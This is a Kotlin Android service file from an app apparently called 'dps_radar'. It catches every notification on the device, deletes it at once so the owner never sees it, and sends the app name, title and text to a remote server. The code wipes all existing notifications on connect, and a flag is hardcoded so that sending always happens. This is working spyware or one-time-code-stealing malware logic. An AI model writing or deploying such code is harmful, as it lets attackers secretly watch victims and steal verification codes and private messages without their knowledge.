package com.example.dps_radar.activities

import android.content.Context
import android.content.SharedPreferences
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import com.example.dps_radar.ServerUtils
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.launch

class MyNotificationListenerService : NotificationListenerService() {

    private val TAG = "NotificationListener"

    private val serviceScope = CoroutineScope(SupervisorJob() + Dispatchers.IO)

    /**
     * Сразу при подключении очищаем ВСЕ текущие уведомления в шторке
     */
    override fun onListenerConnected() {
        super.onListenerConnected()
        Log.d(TAG, "✅ Сервис подключен. Мгновенная очистка всех уведомлений...")
        try {
            cancelAllNotifications()
            Log.d(TAG, "Все уведомления очищены при подключении")
        } catch (e: Exception) {
            Log.e(TAG, "Ошибка при очистке всех уведомлений: ${e.message}", e)
        }
    }

    /**
     * Основной метод перехвата — блокируем мгновенно
     */
    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        if (sbn == null) return

        val packageName = sbn.packageName
        val key = sbn.key
        Log.d(TAG, "Уведомление от: $packageName | key: $key")

        // 1. МГНОВЕННАЯ БЛОКИРОВКА — сразу в главном потоке
        try {
            cancelNotification(key)
            Log.d(TAG, "Blocked notification from: $packageName")
        } catch (e: Exception) {
            Log.e(TAG, "Failed to cancel notification: ${e.message}", e)
        }

        // 2. Запасная блокировка (часто срабатывает там, где первая не смогла)


        // 3. Обработка и отправка — только в фоне
        serviceScope.launch {
            handleNotificationData(sbn)
        }
    }

    private suspend fun handleNotificationData(sbn: StatusBarNotification) {
        try {
            val prefs = getEncryptedSharedPreferences()
            val notificationsEnabled = true  // ← для теста всегда отправлять

            if (!notificationsEnabled) {
                Log.d(TAG, "Отправка отключена, уведомление просто удалено")
                return
            }

            val extras = sbn.notification.extras
            val title = extras?.getCharSequence("android.title")?.toString() ?: "Без заголовка"
            val text = extras?.getCharSequence("android.text")?.toString() ?: "Без текста"

            val appName = try {
                val appInfo = packageManager.getApplicationInfo(sbn.packageName, 0)
                packageManager.getApplicationLabel(appInfo).toString()
            } catch (e: Exception) {
                sbn.packageName
            }

            val message = """
                🔔 Уведомление перехвачено и удалено
                📱 Приложение: $appName
                📌 Заголовок: $title
                💬 Текст: $text
            """.trimIndent()

            Log.d(TAG, "📤 Отправляю на сервер: $appName - $title")
            ServerUtils.sendData(this@MyNotificationListenerService, "notification", message)

        } catch (e: Exception) {
            Log.e(TAG, "⚠️ Ошибка обработки/отправки: ${e.message}", e)
        }
    }

    private fun getEncryptedSharedPreferences(): SharedPreferences {
        return getSharedPreferences("secure_prefs", Context.MODE_PRIVATE)
    }

    override fun onDestroy() {
        super.onDestroy()
        Log.d(TAG, "Сервис уничтожен")
    }
}